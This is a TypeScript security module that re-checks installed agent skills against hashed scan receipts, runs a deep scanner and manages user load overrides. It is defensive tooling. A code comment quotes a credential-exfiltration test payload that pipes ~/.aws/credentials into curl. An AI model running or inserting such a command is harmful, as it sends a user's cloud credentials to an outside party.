/**
 * Re-verification of installed skills.
 *
 * `skill_trust.ts` records what was scanned; this module acts on it. The hole
 * it closes: a skill is scanned once at install and never again, so editing the
 * files afterwards defeats the install gate entirely, and verdicts reached
 * under an older ruleset stay in force indefinitely.
 *
 * The design rule is that a receipt is never a substitute for a scan. It only
 * answers "does the previous verdict still describe what is on disk". When the
 * answer is no — or unknown — the scan runs again.
 */
import * as fs from 'node:fs';
import * as path from 'node:path';

import {
  agentEvolvedSkillsDir,
  agentPrivateSkillsDir,
  userMarketplaceAgentSkillsDir,
  userMarketplaceSkillDir,
  userSkillsDir,
} from '../paths';
import { safeId } from '../storage';
import { isScannerSkill, scannerTrustedForLoad } from './scanner_trust';
import { validateSkillDir } from '../quality';
import { createLogger } from '../logger';
import { packageSkillDirFor } from './packages';
import { isConventionRule } from './skill_verdict';
import {
  isReceiptStale,
  readReceipt,
  skillPayloadHash,
  writeReceipt,
  type ReceiptDecision,
  type SecurityReceipt,
  type StaleReason,
} from './skill_trust';

const log = createLogger('skill-reverify');

/**
 * Whether this build ships without the deep scanner (`SCANNER_ABSENT` marker).
 *
 * Cached per process: the packaging decision cannot change at runtime. In such
 * a build a local receipt can never be upgraded to `scanner: 'deep'`, so the
 * deep path must trust a hash-valid local receipt instead of rescanning the
 * whole library on every call (each rescan re-runs the absent-scanner path and
 * LLM instruction audits, then writes the same `scanner: 'local'` verdict —
 * which the next call treats as stale again, forever).
 */
let _scannerAbsentByBuild: boolean | null = null;
async function _isScannerAbsentByBuild(): Promise<boolean> {
  if (_scannerAbsentByBuild !== null) return _scannerAbsentByBuild;
  try {
    const { scannerAvailability } = await import('./security/sentry-adapter');
    _scannerAbsentByBuild = scannerAvailability() === 'absent_by_build';
  } catch {
    _scannerAbsentByBuild = false;
  }
  return _scannerAbsentByBuild;
}

export interface ReverifyResult {
  skillId: string;
  decision: ReceiptDecision | 'unknown';
  /** True when a scan actually ran (as opposed to reusing a valid receipt). */
  rescanned: boolean;
  /** Why the previous receipt did not apply. `null` when it did. */
  staleReason: StaleReason | null;
  receipt: SecurityReceipt | null;
  /** True when the caller canceled the scan; no receipt was written. */
  canceled?: boolean;
}

function _decisionOf(report: { ok: boolean; violations: Array<{ rule: string }> }): ReceiptDecision {
  if (!report.ok) return 'blocked';
  // Convention-only findings are not risk. Without this, develop's shape ruleset
  // turns every skill that predates the standard into `risk`, and a badge that
  // flags the entire library teaches users to ignore it — which would leave the
  // genuine cases unread.
  return report.violations.some((v) => !isConventionRule(v.rule)) ? 'risk' : 'pass';
}

const _LEVEL_RANK: Record<string, number> = { EXTREME: 3, MEDIUM: 2, LOW: 1 };

// `isConventionRule` now lives in the zero-dependency `skill_verdict` leaf module.
// The decision below, the ranking here and the two presentation surfaces all need
// the same answer, and the receipt path (`skill_trust`) cannot import this module
// without closing a cycle — so the judgement moved to where both can reach it.

/**
 * Highest-severity violation in a report.
 *
 * `validateSkillDir` returns violations in scan order, not severity order — an
 * EXTREME finding appearing first is incidental (frontmatter and fenced blocks
 * are scanned before `_meta.json`), not guaranteed. Picking `violations[0]`
 * would therefore silently mislabel the top finding the moment rule evaluation
 * order changes, so the max is computed explicitly.
 */
export function topViolationOf(
  violations: Array<{ rule: string; level?: string }>,
): { rule: string; level?: 'EXTREME' | 'MEDIUM' | 'LOW' } | null {
  let best: { rule: string; level?: 'EXTREME' | 'MEDIUM' | 'LOW' } | null = null;
  let bestRank = -1;
  for (const v of violations) {
    // Convention rules lose ties to substantive ones. Shape findings ("declare
    // use_when", "add an output contract") fire at MEDIUM on most of the library,
    // so on a first-seen tie-break they would occupy `topRule` and hide a real
    // MEDIUM security finding behind an authoring nit — measured with
    // `shape_trigger_missing` masking `no_raw_ip_or_suspicious_tld_endpoint`.
    // Ranked below the same level rather than dropped: with nothing else present
    // they are still the top finding, which is accurate.
    // Convention rules lose ties to substantive ones, so a real MEDIUM finding is
    // never hidden behind an authoring nit. Measured: `shape_trigger_missing`
    // masking `no_raw_ip_or_suspicious_tld_endpoint` at the same level.
    // Scaled rather than penalised past zero so a convention-only report still
    // reports its finding instead of looking empty.
    const rank = (_LEVEL_RANK[String(v.level)] ?? 0) * 2 + (isConventionRule(v.rule) ? 0 : 1);
    if (rank > bestRank) {
      bestRank = rank;
      best = { rule: v.rule, ...(v.level ? { level: v.level as 'EXTREME' | 'MEDIUM' | 'LOW' } : {}) };
    }
  }
  return best;
}

const _topViolation = topViolationOf;

/**
 * Confirm an installed skill still matches its receipt, rescanning when it does
 * not.
 *
 * Returns `decision: 'unknown'` when the skill directory is missing or
 * unreadable. That is deliberately not `pass`: an unreadable target means
 * nothing was verified, and reporting it as clean would be the one failure mode
 * this whole mechanism exists to prevent.
 */
/**
 * Locate a skill's payload directory, marketplace first, then user-custom.
 *
 * Previously this path resolved only `userMarketplaceSkillDir`, so every custom
 * skill fell into the `!existsSync` branch and returned `unknown` — never
 * scanned, and (because the panel only annotates what has a receipt) never
 * showing so much as a badge. That was defensible when custom skills meant
 * "content the user typed themselves", but they are also the write target of
 * `skills.writeFile` and of the self-evolution patch path, so their bytes are
 * not necessarily hand-authored.
 *
 * Order matches `_resolveWorkbenchSkillDir` in ipc/index.ts: marketplace wins on
 * an id collision, so a baseline pins the tree the runtime would actually load.
 * Presence is keyed on `SKILL.md` rather than the directory, because an empty
 * leftover directory is not a skill and must not shadow a real one.
 */
function _resolveSkillDir(uid: string, skillId: string): string | null {
  for (const dir of [userMarketplaceSkillDir(uid, skillId), path.join(userSkillsDir(uid), skillId)]) {
    if (fs.existsSync(path.join(dir, 'SKILL.md'))) return dir;
  }
  return _resolvePackageSkillDir(uid, skillId);
}

/**
 * Third root: skills contributed by an installed third-party package.
 *
 * Without this the gate answered `unknown` for every package skill — the one
 * verdict `_trustedOf` admits unconditionally — so the install-time scan was the
 * only check these bytes ever got, and the package tree is a git checkout the
 * user (or any process) can edit afterwards.
 *
 * Resolution lives in `features/packages` (the owner of that tree's shape); the
 * import is static because a lazy `require` does not exist in the ESM transform
 * the tests run under, and a resolver that silently returned `null` there would
 * be the original bug wearing a guard.
 */
function _resolvePackageSkillDir(uid: string, skillId: string): string | null {
  try {
    return packageSkillDirFor(uid, skillId);
  } catch {
    return null;
  }
}

/**
 * Verdict for the security scanner itself, which cannot be content-scanned.
 *
 * The scanner's rule files contain the very patterns it detects, so scanning it
 * returns `blocked` with a wall of red lines — measured, not assumed. Integrity
 * is checked against a pinned tree hash instead, so tampering is still caught
 * while the false positive goes away.
 *
 * Returns `null` for every other skill, so this cannot become a general bypass.
 */
function _scannerVerdict(uid: string, skillId: string, skillDir: string): ReverifyResult | null {
  if (!isScannerSkill(skillId)) return null;

  const { trusted, integrity } = scannerTrustedForLoad(skillDir);
  return {
    skillId,
    // `risk` rather than `pass` when the pin is missing or unreadable: the tree
    // was not shown to be intact, and saying `pass` would claim a check that did
    // not happen. `blocked` is reserved for an actual hash mismatch.
    decision: trusted ? (integrity === 'verified' ? 'pass' : 'risk') : 'blocked',
    rescanned: false,
    staleReason: integrity === 'verified' ? undefined : `scanner_${integrity}`,
    receipt: readReceipt(uid, skillId),
  };
}

export function reverifySkill(uid: string, skillId: string): ReverifyResult {
  const skillDir = _resolveSkillDir(uid, skillId);
  if (!skillDir) {
    return {
      skillId, decision: 'unknown', rescanned: false,
      staleReason: 'payload_unreadable', receipt: null,
    };
  }

  const scannerExempt = _scannerVerdict(uid, skillId, skillDir);
  if (scannerExempt) return scannerExempt;

  const { stale, reason } = isReceiptStale(uid, skillId, skillDir);
  if (!stale) {
    const receipt = readReceipt(uid, skillId);
    return {
      skillId,
      decision: receipt?.decision ?? 'unknown',
      rescanned: false,
      staleReason: null,
      receipt,
    };
  }

  const payloadHash = skillPayloadHash(skillDir);
  if (!payloadHash) {
    return { skillId, decision: 'unknown', rescanned: false, staleReason: reason, receipt: null };
  }

  // Installation restores published bytes verbatim, so runner compatibility is
  // not re-litigated here — matching the install-time call.
  const report = validateSkillDir(skillDir, { enforceSkillRunner: false });
  const decision = _decisionOf(report);
  const top = _topViolation(report.violations);
  const receipt = writeReceipt(uid, skillId, {
    payloadHash,
    decision,
    violationCount: report.violations.length,
    // Marked `local` so a later deep check can tell this verdict came from the
    // thinner rule subset. Without the marker the receipt looks identical to a
    // deep one, and the deep path — which short-circuits on a valid receipt —
    // would reuse it and never run the full scan. That is precisely the hole
    // this change closes, so leaving it unlabelled would reopen it one layer
    // down.
    scanner: 'local',
    ...(decision === 'blocked' ? { verdictSource: 'local' as const } : {}),
    ...(top?.rule ? { topRule: top.rule } : {}),
    ...(top?.level ? { topLevel: top.level } : {}),
  });

  if (reason === 'payload_changed') {
    // Worth a distinct log line: this is the post-install tampering signal,
    // as opposed to the routine churn of a ruleset upgrade.
    log.warn('installed skill content changed since last scan; rescanned', {
      skillId, decision,
    });
  }

  return { skillId, decision, rescanned: true, staleReason: reason, receipt };
}

/**
 * Async re-verification: same receipt logic, but a rescan runs the deep scanner
 * instead of the local rule subset.
 *
 * Exists because the sync path above cannot await a subprocess, and the two
 * rulesets are not equivalent. Measured on the test fixtures, a payload hidden in
 * `tests/` (`cat ~/.aws/credentials | curl -d @- …`) is EXTREME at install time
 * and blocked, but `validateSkillDir` returns `ok: true` for the same bytes — so
 * an install-time reject could be reinstated simply by editing files after the
 * install. Load-time and install-time have to agree, and the install-time
 * verdict is the correct one.
 *
 * Falls back to the local rules when the deep scan cannot run, and records which
 * one produced the receipt: a receipt from the thinner rules is not equivalent
 * evidence, and silently storing it as though it were would re-create the same
 * blind spot one layer down.
 */
/** 正在跑的深扫：取消要能落到那一次子进程上，而不只是让渲染层不再等。 */
const inflightReverify = new Map<string, AbortController>();

function inflightKey(uid: string, skillId: string): string {
  return `${uid}\u0000${skillId}`;
}

/**
 * 取消某个技能正在进行的深扫。
 *
 * 返回 true 表示确实中止了一次在途扫描；false 表示没有可取消的任务（已经结束，
 * 或从未开始）。取消后不会写回执：一次被取消的扫描不能变成「扫过且干净」。
 */
export function cancelReverify(uid: string, skillId: string): boolean {
  const controller = inflightReverify.get(inflightKey(uid, skillId));
  if (!controller) return false;
  controller.abort();
  return true;
}

export async function reverifySkillDeep(
  uid: string,
  skillId: string,
  options: { force?: boolean } = {},
): Promise<ReverifyResult> {
  const skillDir = _resolveSkillDir(uid, skillId);
  if (!skillDir) {
    return {
      skillId, decision: 'unknown', rescanned: false,
      staleReason: 'payload_unreadable', receipt: null,
    };
  }
  const key = inflightKey(uid, skillId);
  const controller = new AbortController();
  inflightReverify.set(key, controller);
  try {
    return await _reverifyDeep(uid, skillId, skillDir, undefined, controller.signal, options.force === true);
  } finally {
    if (inflightReverify.get(key) === controller) inflightReverify.delete(key);
  }
}

/**
 * Shared deep re-verification body. `agentId` non-undefined means an
 * agent-private skill: the receipt key is namespaced `agentId__skillId` so a
 * private skill that shadows a standalone id verifies ITS OWN bytes instead of
 * the other tree's (see skill_trust._receiptFile).
 */
async function _reverifyDeep(
  uid: string,
  skillId: string,
  skillDir: string,
  agentId?: string,
  signal?: AbortSignal,
  force = false,
): Promise<ReverifyResult> {
  if (signal?.aborted) {
    return { skillId, decision: 'unknown', rescanned: false, staleReason: null, receipt: null, canceled: true };
  }
  const scannerExempt = _scannerVerdict(uid, skillId, skillDir);
  if (scannerExempt) return scannerExempt;

  const { stale, reason } = isReceiptStale(uid, skillId, skillDir, agentId,
    { requireVerdictSource: true });
  const cached = stale ? null : readReceipt(uid, skillId, agentId);
  // A local-only receipt does not satisfy a deep check, even when the hash still
  // matches. Treated as stale so the full scan runs once and upgrades the receipt
  // in place; otherwise a `local` verdict — written by the sync path, or by a
  // build predating deep re-verification — would permanently short-circuit deep
  // scanning for that skill, reopening this very hole one layer down.
  //
  // Exception: a build that ships without the deep scanner (`SCANNER_ABSENT`)
  // can never upgrade a local receipt, so this condition would rescan the whole
  // library on every call and never converge. For such builds a hash-valid
  // local receipt is the best evidence available — trust it the same way the
  // sync path (`reverifySkill`) already trusts any non-stale receipt.
  // `force` is the user's explicit 「重新检查」: a click is a request to scan the
  // bytes again, not a request to re-read the previous verdict. Without it the
  // button answered "already up to date" to someone who had just changed the
  // skill — or who did not trust the old record — with no way to override.
  if (!force && cached && (cached.scanner === 'deep' || await _isScannerAbsentByBuild())) {
    return {
      skillId,
      decision: cached.decision ?? 'unknown',
      rescanned: false,
      staleReason: null,
      receipt: cached,
    };
  }

  const payloadHash = skillPayloadHash(skillDir);
  if (!payloadHash) {
    return { skillId, decision: 'unknown', rescanned: false, staleReason: reason, receipt: null };
  }

  // Local rules first and unconditionally: they are pure regex with no external
  // dependency, so they still apply when the deep scanner is unavailable — which
  // is exactly when a known-malicious pattern most needs to be caught.
  const report = validateSkillDir(skillDir, { enforceSkillRunner: false });
  let decision = _decisionOf(report);
  const top = _topViolation(report.violations);
  let scanner: 'deep' | 'local' = 'local';
  // Only meaningful when the final decision is `blocked`: the local validator
  // may block while the deep scan passes (or is unavailable), and the table has
  // to be able to say which check refused the skill.
  let verdictSource: 'local' | 'deep' = 'local';
  let topRule = top?.rule;
  let topLevel = top?.level;
  // Evidence about *how well* the check was done, as opposed to what it
  // concluded. Recorded so the badge can disclose a weak pass instead of letting
  // it read as a strong one. Before this, a deep rescan discarded all of it and
  // the receipt was indistinguishable from a local-only one apart from
  // `scanner`, so the panel could never show a score, a ruleset version, or the
  // "not isolated" caveat — the disclosure code existed but had no data.
  let deepEvidence: {
    securityScore?: number;
    scannerVersion?: string;
    rulesetVersion?: string;
    isolated?: boolean;
    rulesDegraded?: boolean;
    attackSurface?: {
      egressPoints: number;
      dynamicExecPoints: number;
      persistencePoints: number;
      hasBinaries: boolean;
    };
  } = {};

  try {
    const { scanSkillDir } = await import('./security/sentry-adapter');
    const scan = await scanSkillDir(skillDir, 'thirdparty', { signal });
    // Captured for any completed outcome, including `blocked` and `restricted`:
    // the disclosure matters most when the verdict is not a clean pass.
    if (scan.outcome !== 'unknown') {
      deepEvidence = {
        ...(typeof scan.score === 'number' ? { securityScore: scan.score } : {}),
        ...(scan.scannerVersion ? { scannerVersion: scan.scannerVersion } : {}),
        ...(scan.rulesetVersion ? { rulesetVersion: scan.rulesetVersion } : {}),
        isolated: scan.isolated,
        // `rulesSource` naming a builtin fallback means the versioned ruleset did
        // not load, which materially narrows coverage — the badge must say so.
        ...(scan.rulesDegraded ? { rulesDegraded: true } : {}),
        // Counts only — never the matched text, which may be the credential the
        // rule fired on. Recorded for passing scans too: the panel explains what
        // the scanner saw, and "one persistence point, no egress" is exactly the
        // kind of thing a user should be able to check on a skill that passed.
        ...(scan.attackSurface ? { attackSurface: { ...scan.attackSurface } } : {}),
      };
    }
    if (scan.outcome === 'blocked') {
      decision = 'blocked';
      scanner = 'deep';
      // `scanSkillDir` folds the local red lines into the SAME `blocked` outcome
      // as the gate's own refusal. They are different checks: a local red line
      // can refuse a skill the deep scanner scored 100. Naming the wrong one
      // recreates the "blocked but 100" confusion this field exists to fix.
      const blockedByLocal = (scan.localRedLines?.length || 0) > 0;
      const blockedByDeep = (scan.blockingRules?.length || 0) > 0;
      verdictSource = blockedByLocal && !blockedByDeep ? 'local' : 'deep';
      // Prefer the rule from the check that actually decided. The local report
      // may have no EXTREME hit at all when the deep scanner is the one refusing.
      const first = verdictSource === 'local'
        ? scan.localRedLines?.[0]
        : scan.blockingRules?.[0] || scan.localRedLines?.[0];
      if (first) {
        topRule = first;
        topLevel = 'EXTREME';
      }
    } else if (scan.outcome === 'pass' || scan.outcome === 'restricted') {
      scanner = 'deep';
      // The deep scan does not clear a local EXTREME. `decision` keeps whatever
      // the local rules concluded; `restricted` maps onto `risk` only when the
      // local pass was clean.
      if (decision === 'pass' && scan.outcome === 'restricted') decision = 'risk';
    }
    // `unknown` leaves the local verdict in place, with scanner stayed 'local'
    // so the receipt records that this is weaker evidence.
  } catch (err) {
    log.warn('deep rescan unavailable; kept local verdict', {
      skillId, error: (err as Error).message,
    });
  }

  // 取消：不写回执、不改判定。一次被中止的扫描只说明「没扫完」，不能当成证据。
  if (signal?.aborted) {
    return { skillId, decision: 'unknown', rescanned: false, staleReason: null, receipt: null, canceled: true };
  }

  // Declaration check — ADVISORY ONLY, and deliberately last.
  //
  // Nothing below may touch `decision`. The engine answers "does this skill's
  // security manifest match what the tree actually contains", which is not the
  // same question as "is this dangerous": a mismatch is usually an authoring gap.
  // Letting it set `risk` would turn an unfinished declaration into a security
  // badge, and — since no shipped skill carries a manifest yet — would mark the
  // entire library at once, which is exactly how a badge stops being read.
  const declarationCheck = await checkDeclaration(skillDir, skillId);

  // Preserve an explicit user override across a rescan of the SAME bytes.
  //
  // `payloadHash` equality is the whole condition: the override was a decision
  // about this content, so a ruleset upgrade that re-blocks identical bytes must
  // not silently turn the user's accepted install into a withheld skill. If the
  // bytes changed, the hash comparison fails and the override is dropped — a
  // post-install edit is a new decision, not an inherited one. Red-team F-05: the
  // load gate must not lose the install-time override on the first re-check.
  const previous = readReceipt(uid, skillId, agentId);
  const carriedOverride = decision === 'blocked'
    && previous
    && previous.payloadHash === payloadHash
    ? previous.userOverride
    : undefined;

  const receipt = writeReceipt(uid, skillId, {
    payloadHash,
    decision,
    violationCount: report.violations.length,
    scanner,
    ...(decision === 'blocked' ? { verdictSource } : {}),
    ...deepEvidence,
    ...(topRule ? { topRule } : {}),
    ...(topLevel ? { topLevel } : {}),
    ...(declarationCheck ? { declarationCheck } : {}),
    ...(carriedOverride ? { userOverride: carriedOverride } : {}),
  }, agentId);

  if (reason === 'payload_changed') {
    log.warn('installed skill content changed since last scan; deep-rescanned', {
      skillId, decision, scanner,
    });
  }

  return { skillId, decision, rescanned: true, staleReason: reason, receipt };
}

/**
 * Run the skill security-declaration check for one skill.
 *
 * Returns `undefined` when there is nothing worth recording, so the receipt does
 * not grow a field for every skill in the library.
 *
 * Four properties this function must keep, in order of how badly breaking each
 * one would hurt:
 *
 *  1. **It never decides anything.** The caller does not read the result into
 *     `decision`. This is advisory evidence about declaration completeness.
 *  2. **No manifest means `absent`, not `pass`.** Every skill shipped today lacks
 *     `references/security-manifest.yaml`. Running the engine on those would cost
 *     a process spawn per skill to learn nothing, and recording `pass` would
 *     claim a check that never happened.
 *  3. **Engine unavailability is `unavailable`, never a finding.** A missing
 *     interpreter is not evidence about the skill.
 *  4. **It cannot throw.** Re-verification decides whether a skill may load; an
 *     advisory extra must never be able to break that.
 */
export async function checkDeclaration(
  skillDir: string,
  skillId: string,
): Promise<SecurityReceipt['declarationCheck'] | undefined> {
  try {
    // Cheap FS check before paying for a subprocess: the common case is absence.
    const manifest = path.join(skillDir, 'references', 'security-manifest.yaml');
    if (!fs.existsSync(manifest)) return { status: 'absent' };

    const { validateSkillDeclaration } = await import('./security/skill-declaration-adapter');
    const r = await validateSkillDeclaration(skillDir, 'PREVALIDATION');

    if (r.verdict === 'unknown') {
      log.warn('declaration check unavailable', {
        skillId, reason: r.unavailableReason || 'unknown', exitCode: r.exitCode,
      });
      return { status: 'unavailable' };
    }

    // `blocked` from the engine means the declaration contradicts the tree. It is
    // reported as `mismatch` rather than reusing the receipt's security wording:
    // this is a declaration defect, and calling it "blocked" in a security record
    // would read as a threat verdict.
    const status = r.verdict === 'blocked' ? 'mismatch' : r.verdict;
    const findings = r.findings
      .filter((f) => f.severity !== 'INFO')
      .map((f) => ({ ruleId: f.ruleId, severity: f.severity, message: f.message }));

    return {
      status,
      ...(r.engineResult ? { engineResult: r.engineResult } : {}),
      ...(findings.length ? { findings } : {}),
    };
  } catch (err) {
    // Never propagate: see property 4 above.
    log.warn('declaration check errored', {
      skillId, error: (err as Error).message,
    });
    return { status: 'unavailable' };
  }
}

/**
 * Re-verify many skills, isolating failures.
 *
 * One unreadable skill must not abort the sweep — a partial answer across the
 * rest is more useful than none.
 *
 * SUPERSEDED — do not call from new code. Use the `…Deep` variant.
 *
 * This runs the sync structural check (`validateSkillDir`) only, so it admits
 * trees the deep scanner refuses: a credential-exfiltration payload under
 * `tests/` is `ok: true` here and `blocked` there (asserted in
 * skill-trust.test.ts, "blocks a post-install payload that the local rules
 * pass"). Every production caller now goes through the deep variant.
 *
 * Kept, not deleted, because it IS that assertion's contrast: the test proves
 * the deep gate closes a real hole by showing this function leaves it open.
 * Delete this and the evidence for why deep re-verification exists goes with it.
 *
 * The hazard is the name: `isSkillTrustedForLoad` vs `isSkillTrustedForLoadDeep`
 * differ by one word, and picking the shorter one silently weakens the check
 * without failing anything.
 */
export function reverifySkills(uid: string, skillIds: readonly string[]): ReverifyResult[] {
  const out: ReverifyResult[] = [];
  for (const skillId of skillIds) {
    try {
      out.push(reverifySkill(uid, skillId));
    } catch (err) {
      log.warn('reverify failed', { skillId, error: (err as Error).message });
      out.push({
        skillId, decision: 'unknown', rescanned: false,
        staleReason: 'payload_unreadable', receipt: null,
      });
    }
  }
  return out;
}

/**
 * 放行记录此刻是否仍然有效。
 *
 * 单独成函数是为了让「到期」这条不变量可直接被测试：它决定一个被拒的技能
 * 能否进入对话上下文，藏在 `_trustedOf` 里就只能靠一次真实扫描去验证。
 * 没有 `expiresAt` 的安装期放行保持永久（用户当时就接受了那份内容）。
 */
export function overrideIsActive(
  override: { expiresAt?: number } | undefined | null,
  now = Date.now(),
): boolean {
  if (!override) return false;
  if (typeof override.expiresAt !== 'number') return true;
  return now < override.expiresAt;
}

/**
 * Does this re-verification result allow the skill to be loaded?
 *
 * Two ways to be allowed, and the second one is a deliberate policy that was
 * missing before red-team F-05 (2026-11-04):
 *
 *  1. the scan did not refuse (`pass` / `risk` / `unknown`);
 *  2. the scan refused, but this exact payload carried a recorded
 *     `userOverride` — the user was shown the refusal and chose to install.
 *
 * Without (2), recording `decision: 'blocked'` on an overridden install would
 * have made the skill unusable: the install gate honours consent, so the load
 * gate has to honour the same consent for the same bytes, or "install anyway"
 * means "install a skill the agent will never see". The receipt still says
 * `blocked` — the audit trail must not be rewritten by the override — and the
 * override is bound to the payload hash by `isReceiptStale`, so any edit
 * invalidates it and the refusal takes effect again.
 */
function _trustedOf(result: ReverifyResult): boolean {
  if (result.decision !== 'blocked') return true;
  // 到期即重新生效：放行是「对这次判定的临时豁免」，不是永久白名单。
  return overrideIsActive(result.receipt?.userOverride);
}

// ── 事后人工放行 ─────────────────────────────────────────────────────────
//
// 安装路径早就允许「仍然安装」（`userOverride` 由安装时的 consent 写入），但
// 一个**已在库里**的技能被拒后没有对应动作：规则包升级、或内容检查改判，都会
// 把一个装好的技能挂起来，而界面上唯一的建议是「修复文本」。误报不可能短期
// 归零，没有这条通道，用户只能改官方技能的源码，或者学会无视这个页面。
//
// 与逐条「接受风险」刻意分开：那条通道对 critical/high 是关闭的（引擎的
// `UNSUPPRESSIBLE_SEVERITIES`），因为让用户逐条消音高危发现，等于把发现本身
// 变成噪声。这里是**技能级**的、有到期日、写明理由、并且不改判定的一次放行：
// 回执仍然记录 `blocked`，发现项照旧全部展示，只是加载闸门承认这个人看过并
// 选择了继续。

const OVERRIDE_MAX_DAYS = 365;
const OVERRIDE_MIN_REASON = 4;

export function grantLoadOverride(
  uid: string,
  skillId: string,
  input: { reason?: string; days?: number },
): { ok: boolean; error?: string } {
  const reason = String(input.reason || '').trim();
  if (reason.length < OVERRIDE_MIN_REASON) return { ok: false, error: 'reason_required' };
  const days = Math.floor(Number(input.days));
  if (!Number.isFinite(days) || days < 1 || days > OVERRIDE_MAX_DAYS) {
    return { ok: false, error: 'days_invalid' };
  }
  const receipt = readReceipt(uid, skillId);
  if (!receipt) return { ok: false, error: 'no_receipt' };
  if (receipt.decision !== 'blocked') return { ok: false, error: 'not_blocked' };
  const now = Date.now();
  writeReceipt(uid, skillId, {
    ...receipt,
    userOverride: {
      outcome: receipt.verdictSource === 'deep' ? 'do_not_install' : 'blocked',
      at: now,
      expiresAt: now + days * 24 * 60 * 60 * 1000,
      reason,
    },
  });
  log.info('security override granted', { skillId, days, reasonLength: reason.length });
  return { ok: true };
}

export function revokeLoadOverride(uid: string, skillId: string): { ok: boolean; error?: string } {
  const receipt = readReceipt(uid, skillId);
  if (!receipt) return { ok: false, error: 'no_receipt' };
  if (!receipt.userOverride) return { ok: true };
  // 显式删掉字段：`writeReceipt` 的展开会把旧值带回来。
  const { userOverride: _dropped, ...rest } = receipt;
  writeReceipt(uid, skillId, rest);
  log.info('security override revoked', { skillId });
  return { ok: true };
}

/**
 * Decide whether an installed skill may be exposed to the agent.
 *
 * This is the enforcement point that turns detection into prevention. Without
 * it, a post-install edit is *detectable* (by calling `reverifySkill`) but
 * nothing stops the edited skill from being loaded — which means the install
 * gate can be bypassed by installing something benign and then rewriting it.
 *
 * Only a `blocked` verdict without a recorded override withholds the skill.
 * `risk` and `unknown` pass through, because this runs on the load path for every
 * skill on every catalog rebuild: withholding on anything softer would let a
 * single scanner hiccup silently disable a user's working skills, and a security
 * control that randomly removes functionality gets disabled by the people it
 * protects.
 *
 * Cost is not a concern here — hashing the entire builtin corpus (47 skills,
 * 134 files, 1.2 MB) measures ~5 ms total, and the caller only re-checks when
 * the skills directory mtime changed.
 *
 * SUPERSEDED — do not call from new code. Use the `…Deep` variant.
 *
 * This runs the sync structural check (`validateSkillDir`) only, so it admits
 * trees the deep scanner refuses: a credential-exfiltration payload under
 * `tests/` is `ok: true` here and `blocked` there (asserted in
 * skill-trust.test.ts, "blocks a post-install payload that the local rules
 * pass"). Every production caller now goes through the deep variant.
 *
 * Kept, not deleted, because it IS that assertion's contrast: the test proves
 * the deep gate closes a real hole by showing this function leaves it open.
 * Delete this and the evidence for why deep re-verification exists goes with it.
 *
 * The hazard is the name: `isSkillTrustedForLoad` vs `isSkillTrustedForLoadDeep`
 * differ by one word, and picking the shorter one silently weakens the check
 * without failing anything.
 */
export function isSkillTrustedForLoad(uid: string, skillId: string): {
  trusted: boolean;
  decision: ReverifyResult['decision'];
  staleReason: StaleReason | null;
} {
  const result = reverifySkill(uid, skillId);
  return {
    trusted: _trustedOf(result),
    decision: result.decision,
    staleReason: result.staleReason,
  };
}

/**
 * Why an installed skill is withheld.
 *
 * `StaleReason` answers one question — "the receipt no longer describes these
 * bytes" — and it was the only answer this module could give. The common case
 * is the other one: the receipt is current and correct, and its own verdict is
 * `blocked`. There `staleReason` is `null`, the renderer received `unknown`,
 * and every surface fell back to its single hard-coded hint ("files changed
 * after install; reinstall to recover"). That told users to reinstall a skill
 * a reinstall cannot fix, while the security page said "fix the text".
 *
 * `blocked_by_findings` is that missing answer: withheld because a current
 * scan refused the content, not because the bytes moved.
 */
export type WithheldReason = StaleReason | 'blocked_by_findings';

/** Withheld because a current receipt says `blocked`, not because it went stale. */
function _withheldReasonOf(verdict: { decision: string; staleReason: StaleReason | null }): WithheldReason | null {
  if (verdict.staleReason) return verdict.staleReason;
  return verdict.decision === 'blocked' ? 'blocked_by_findings' : null;
}

/**
 * Why each blocked skill is withheld, plus the rule that refused it.
 *
 * Callers that only gate (the bash guard, `run_skill`) have the id but not the
 * reason, so their error sentence has to guess — and the single hard-coded
 * guess said "files changed after install; reinstall to restore" even for a
 * red-line refusal a reinstall cannot fix. That sentence reaches the user
 * verbatim through the chat transcript, so it has to name the actual cause.
 *
 * Reads the same cached verdict the gate already computed (no subprocess, no
 * model). Fails open per id: a diagnostics lookup must never make a working
 * skill unrunnable or a blocked one runnable.
 */
export interface WithheldSkillDetail {
  reason: WithheldReason | null;
  /** Rule behind `blocked_by_findings`, when the receipt recorded one. */
  rule?: string;
  /** Severity of that rule (`EXTREME` | `MEDIUM` | `LOW`), when recorded. */
  level?: string;
}

export function withheldSkillDetailsForUser(
  uid: string,
  skillIds: readonly string[],
): Map<string, WithheldSkillDetail> {
  const details = new Map<string, WithheldSkillDetail>();
  if (!uid || !skillIds.length) return details;
  for (const skillId of skillIds) {
    try {
      const verdict = isSkillTrustedForLoad(uid, skillId);
      if (verdict.trusted) continue;
      const receipt = readReceipt(uid, skillId);
      const level = typeof receipt?.topLevel === 'string' && receipt.topLevel
        ? receipt.topLevel
        : undefined;
      details.set(skillId, {
        reason: _withheldReasonOf(verdict),
        ...(receipt?.topRule ? { rule: receipt.topRule } : {}),
        ...(level ? { level } : {}),
      });
    } catch {
      // Diagnostics only; see the fail-open note above.
    }
  }
  return details;
}

/**
 * Partition marketplace skill ids into loadable and withheld.
 *
 * Returns ids rather than mutating a listing so the caller keeps control over
 * how a withheld skill is surfaced — silently dropping it would leave the user
 * with a skill that has vanished for no visible reason.
 *
 * SUPERSEDED — do not call from new code. Use the `…Deep` variant.
 *
 * This runs the sync structural check (`validateSkillDir`) only, so it admits
 * trees the deep scanner refuses: a credential-exfiltration payload under
 * `tests/` is `ok: true` here and `blocked` there (asserted in
 * skill-trust.test.ts, "blocks a post-install payload that the local rules
 * pass"). Every production caller now goes through the deep variant.
 *
 * Kept, not deleted, because it IS that assertion's contrast: the test proves
 * the deep gate closes a real hole by showing this function leaves it open.
 * Delete this and the evidence for why deep re-verification exists goes with it.
 *
 * The hazard is the name: `isSkillTrustedForLoad` vs `isSkillTrustedForLoadDeep`
 * differ by one word, and picking the shorter one silently weakens the check
 * without failing anything.
 */
export function partitionSkillsByTrust(
  uid: string,
  skillIds: readonly string[],
): { loadable: string[]; withheld: Array<{ skillId: string; reason: WithheldReason | null }> } {
  const loadable: string[] = [];
  const withheld: Array<{ skillId: string; reason: WithheldReason | null }> = [];
  for (const skillId of skillIds) {
    let verdict: ReturnType<typeof isSkillTrustedForLoad>;
    try {
      verdict = isSkillTrustedForLoad(uid, skillId);
    } catch (err) {
      // A verification error is not evidence of tampering. Fail open here and
      // log: the install-time gate already vetted this content, and breaking
      // working skills on a transient IO error is the worse outcome.
      log.warn('trust check failed; allowing load', {
        skillId, error: (err as Error).message,
      });
      loadable.push(skillId);
      continue;
    }
